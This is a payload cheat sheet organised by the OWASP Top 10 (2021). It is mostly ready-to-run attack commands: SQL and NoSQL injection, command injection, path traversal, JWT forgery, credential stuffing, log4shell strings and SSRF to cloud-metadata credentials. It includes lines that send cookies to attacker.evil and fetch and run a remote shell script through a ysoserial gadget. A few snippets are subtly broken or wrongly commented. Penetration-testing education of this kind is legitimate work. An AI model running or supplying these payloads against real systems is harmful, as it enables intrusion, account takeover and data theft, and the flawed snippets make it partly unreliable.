# OWASP Top 10 — Exploit Commands & Payloads (2021)

Working commands and payloads to **test your own apps / labs** against the OWASP
Top 10. Every snippet is self-contained — replace `TARGET` / IDs with your lab's
values. Use these only on systems you own or have explicit permission to test.

> ⚠️ Ethics first: never run these against systems you don't own. These are the
> same payloads used in Bug Bounty programs, CTF labs and pentests.

---

## A01 · Broken Access Control

The most common bug: the server trusts the client instead of verifying ownership.

### IDOR — object ID guessing

```bash
# Grab another user's invoice by iterating the ID
for id in $(seq 1 100); do
  curl -s -b "session=$COOKIE" "https://TARGET/api/invoice/$id"
done

# Direct object reference — try other users' profiles
curl -s "https://TARGET/profile?id=2"                # legit user?
curl -s "https://TARGET/profile?id=3"                # other user → IDOR
curl -s "https://TARGET/api/users/1/balance"         # horizontal
curl -s "https://TARGET/api/users/0/balance"         # vertical (admin=0)
```

### Path traversal

```bash
curl --path-as-is "https://TARGET/download?file=../../../etc/passwd"
curl --path-as-is "https://TARGET/img?name=..%2f..%2f..%2fetc%2fpasswd"
curl --path-as-is "https://TARGET/static/..%2f..%2f..%2f..%2fetc%2fpasswd"
```

### HTTP method tampering

```bash
# Admin panel often only hides the DELETE on the UI
curl -X DELETE "https://TARGET/api/admin/users/7"
curl -X PATCH -d '{"role":"admin"}' "https://TARGET/api/me"
curl -X PUT -d '{"admin":true}' "https://TARGET/api/me"
curl -H "X-Original-URL: /admin" "https://TARGET/anything"
```

### Insecure direct object + referer / origin bypass

```bash
curl -H "Referer: https://TARGET/admin" "https://TARGET/admin"
curl -H "Origin: https://TARGET" "https://TARGET/admin/api"
```

---

## A02 · Cryptographic Failures

Sensitive data in transit, at rest, or hardcoded secrets.

```bash
# 1. Weak / no TLS — force a downgrade and sniff
curl -s --ciphers 'AES128-SHA' https://TARGET/login    # TLS1.0/1.1 labs
openssl s_client -connect TARGET:443 -tls1_2 -cipher 'AES128-SHA' </dev/null

# 2. Hardcoded secrets in the client bundle
grep -rEi "(api[_-]?key|secret|token)\s*[=:]\s*[\"'][A-Za-z0-9_\-]{8,}" ./bundle.js

# 3. Base64 "encryption" (encoding != encryption)
echo -n "admin:secret" | base64          # looks encrypted, it's not
curl -s -H "Authorization: Basic $(echo -n admin:admin | base64)" https://TARGET/

# 4. Weak hashes for passwords
echo -n "password" | md5sum
echo -n "password" | sha1sum
# crack a leaked hash
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
hashcat -m 0 hash.txt /usr/share/wordlists/rockyou.txt
```

---

## A03 · Injection

### SQL injection

```bash
# Classic error-based / UNION
curl -s "https://TARGET/search?q='"
curl -s "https://TARGET/search?q='%20OR%201=1--"
curl -s "https://TARGET/search?q='%20UNION%20SELECT%20null,null,username,password%20FROM%20users--"

# Boolean / time-based blind
curl -s "https://TARGET/search?q=admin'%20AND%201=1--"     # matches
curl -s "https://TARGET/search?q=admin'%20AND%201=2--"     # no match
curl -s "https://TARGET/login?user=admin'%20OR%20'1'='1&pass=x"

# Automated — full extraction
sqlmap -u "https://TARGET/search?q=x" --dbs
sqlmap -u "https://TARGET/search?q=x" -D app --tables
sqlmap -u "https://TARGET/search?q=x" -D app -T users --dump --batch
sqlmap -u "https://TARGET/search?q=x" --forms --crawl=2 --batch
```

### NoSQL injection (MongoDB)

```bash
# JSON body with operator injection
curl -s -X POST https://TARGET/api/login \
  -H "Content-Type: application/json" \
  -d '{"username": {"$ne": null}, "password": {"$ne": null}}'

curl -s -X POST https://TARGET/api/login \
  -d '{"username":"admin","password":{"$gt":""}}'

# In URL query strings
curl -s 'https://TARGET/api/users?username[$ne]=null'
curl -s 'https://TARGET/api/users?username[$regex]=^adm&password[$ne]=x'
```

### Command injection

```bash
# RCE via app that calls the shell
curl -s "https://TARGET/ping?host=127.0.0.1"
curl -s "https://TARGET/ping?host=127.0.0.1;id"
curl -s "https://TARGET/ping?host=127.0.0.1%7Ccat%20/etc/passwd"
curl -s "https://TARGET/ping?host=$(echo$(base64 -w0 /etc/passwd))"   # filter bypass

# Blind (time / out-of-band)
curl -s "https://TARGET/ping?host=x%26sleep%205"
curl -s "https://TARGET/ping?host=x%26nslookup%20LOGIN.$YOUR_DOMAIN"
```

### XSS — stored / reflected / DOM

```html
<script>alert(document.domain)</script>
"><svg/onload=alert(document.cookie)>
<img src=x onerror="fetch('https://attacker.evil/?c='+document.cookie)">
javascript:fetch('/api/users').then(r=>r.json()).then(j=>alert(JSON.stringify(j)))
```

```bash
# Reflected
curl -s "https://TARGET/search?q=%3Cscript%3Ealert(1)%3C%2Fscript%3E"
# DOM (never leaves the server — test in the browser console)
curl -s "https://TARGET/#"><img/src=x onerror=alert(document.domain)>"
```

---

## A04 · Insecure Design

Missing business-logic checks — the code works, the *logic* is wrong.

```bash
# Negative quantity / price tampering
curl -s -X POST https://TARGET/api/cart -d '{"item": 1, "qty": -5}'   # credit
curl -s -X POST https://TARGET/api/order -d '{"item": 1, "price": 0.01}'
curl -s -X POST https://TARGET/api/checkout -H "Content-Type: application/json" \
  -d '{"coupon":"PROMO","applied":true,"amount":0}'

# Rate limit bypass
for i in $(seq 1 100); do curl -s -X POST https://TARGET/api/otp -d '{"code":"1234"}'; done
curl -s -X POST https://TARGET/api/otp -H "X-Forwarded-For: 1.2.3.$i" -d '{"code":"1234"}'

# Forgot-password user enumeration
curl -s -o /dev/null -w "%{http_code}\n" -X POST https://TARGET/forgot -d 'u=known@user.com'
curl -s -o /dev/null -w "%{http_code}\n" -X POST https://TARGET/forgot -d 'u=ghost@user.com'
```

---

## A05 · Security Misconfiguration

Defaults, debug endpoints, verbose errors, missing headers.

```bash
# Directory listing / default files
curl -s "https://TARGET/" | grep -E "(Index of|listing directory)"
curl -s "https://TARGET/.git/config"
curl -s "https://TARGET/.env"
curl -s "https://TARGET/robots.txt"
curl -s "https://TARGET/admin"
curl -s "https://TARGET/debug/status"
curl -s "https://TARGET/actuator/env"          # Spring
curl -s "https://TARGET/wp-json/wp/v2/users"   # WP user dump

# Missing security headers
curl -sI https://TARGET | grep -iE "strict-transport|content-security|x-frame|x-content"

# Verbose errors leak stack traces
curl -s "https://TARGET/api/user?x=1'" | grep -iE "SQLSTATE|stack trace|at Object|Error"
```

---

## A06 · Vulnerable & Outdated Components

Scan for known CVEs — then exploit a known one.

```bash
# Fingerprint
curl -sI https://TARGET | grep -i "server\|x-powered"
curl -s "https://TARGET" | grep -oE 'wp-content|react|jquery|bootstrap|angular' | sort -u

# Automated scans
nuclei -u https://TARGET -t cves/           # CVE templates
wpscan --url https://TARGET --enumerate vp  # WordPress
testssl.sh https://TARGET                   # TLS/component age
npm audit --json                            # your own app's deps

# Example: log4shell (Log4j < 2.15)
curl -s "https://TARGET/login" -H 'User-Agent: ${jndi:ldap://YOUR-DNSLOG/exploit}'
curl -s "https://TARGET/search?q=${jndi:ldap://YOUR-DNSLOG/x}"
```

---

## A07 · Identification & Authentication Failures

Weak auth, session bugs, credential stuffing.

```bash
# Credential stuffing / default creds
hydra -L users.txt -P pass.txt https://TARGET -m POST /login -F -t 4
for pw in admin password 123456 hunter; do
  curl -s -X POST https://TARGET/login -d "u=admin&p=$pw" | grep -q "Welcome" && echo "HIT: $pw"
done

# Session fixation / predictable cookies
curl -sI https://TARGET/ | grep -i set-cookie
curl -s https://TARGET/ -H "Cookie: session=$(python3 -c 'print("A"*64)')"

# JWT attacks
# 1. alg:none
curl -s https://TARGET/api/me -H "Authorization: Bearer $(python3 - <<'EOF'
import base64,json
h=base64.urlsafe_b64encode(json.dumps({"alg":"none"}).encode()).rstrip(b"=").decode()
p=base64.urlsafe_b64encode(json.dumps({"sub":"admin"}).encode()).rstrip(b"=").decode()
print(f"{h}.{p}.")
EOF
)"
# 2. weak secret
jwt_tool eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9... -C -d wordlist.txt

# No lockout on login
for i in $(seq 1 10); do curl -s -X POST https://TARGET/login -d "u=admin&p=wrong"; done
```

---

## A08 · Software & Data Integrity Failures

Trusting code/data you didn't sign — deserialization, unsigned updates.

```bash
# Insecure deserialization (PHP)
# send serialized object with a magic-method gadget:
curl -s -X POST https://TARGET/api/upload \
  -d 'O:8:"Example":1:{s:4:"hook";s:2:"id";}' -H "Cookie: data=$(echo -n '...' | base64)"

# Java: ysoserial gadget → RCE
ysoserial CommonsCollections1 'curl http://YOUR-SERVER/shell.sh|sh' | base64 -w0

# Unsigned package / dependency confusion
# upload a private-named package with the same version → app pulls the malicious one
# test by overriding the registry:
npm config set @yourscope:registry https://YOUR-MALICIOUS-REGISTRY

# CSRF (integrity of the request) — classic:
curl -s -X POST https://TARGET/change-password -d 'newpw=owned' \
  -H "Origin: https://attacker.evil"        # should be REJECTED
```

---

## A09 · Security Logging & Monitoring Failures

No logs = attackers own your app silently. Test what's NOT recorded.

```bash
# Failed logins / IDOR hits / tampered payloads leave no trace?
curl -s -X POST https://TARGET/login -d "u=admin&p=wrong1"
curl -s "https://TARGET/api/invoice/9999"
curl -s "https://TARGET/search?q=' OR 1=1--"

# Then check your SIEM / server logs:
grep -iE "wrong1|invoice/9999|OR 1=1" /var/log/nginx/access.log   # empty = failing A09
```

---

## A10 · Server-Side Request Forgery (SSRF)

The server fetches a URL *you* control.

```bash
# Cloud metadata (the classic)
curl -s "https://TARGET/fetch?url=http://169.254.169.254/latest/meta-data/"
curl -s "https://TARGET/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/admin"

# Local file read via file://
curl -s "https://TARGET/fetch?url=file:///etc/passwd"
curl -s "https://TARGET/fetch?url=file:///etc/ssh/sshd_config"

# Internal network discovery
curl -s "https://TARGET/fetch?url=http://127.0.0.1:8080/admin"
curl -s "https://TARGET/fetch?url=http://10.0.0.1/health"
curl -s "https://TARGET/fetch?url=http://internal.private/status"

# Bypass blocklists
curl -s "https://TARGET/fetch?url=http://2130706433/"              # 127.0.0.1 decimal
curl -s "https://TARGET/fetch?url=http://0177.0.0.1/"              # octal
curl -s "https://TARGET/fetch?url=http://localhost@attacker.evil/" # userinfo trick
curl -s "https://TARGET/fetch?url=https://attacker.evil/?u=http://169.254.169.254"
```

---

## Pro automation loop (quick full pass)

```bash
TARGET="https://your-lab.example"

curl -sI "$TARGET"                                  # headers + fingerprint
curl -s "$TARGET/robots.txt"                        # hidden paths
curl -s "$TARGET/.env" ".git/config" 2>/dev/null    # leaked secrets
curl -s "$TARGET/search?q='"                        # SQLi probe
curl -s "$TARGET/search?q=%3Cscript%3Ealert(1)%3C%2Fscript%3E"  # XSS probe
curl -s "$TARGET/fetch?url=http://169.254.169.254"  # SSRF probe
nuclei -u "$TARGET" -t cves/                        # CVE scan
sqlmap -u "$TARGET/search?q=x" --batch --dbs        # automated SQLi
```

---

### Reference

- [OWASP Top 10](https://owasp.org/Top10/)
- [Payloads All The Things](https://github.com/swisskyrepo/PayloadsAllTheThings)
- [OWASP Juice Shop](https://owasp.org/www-project-juice-shop/) — a legal playground for all of the above
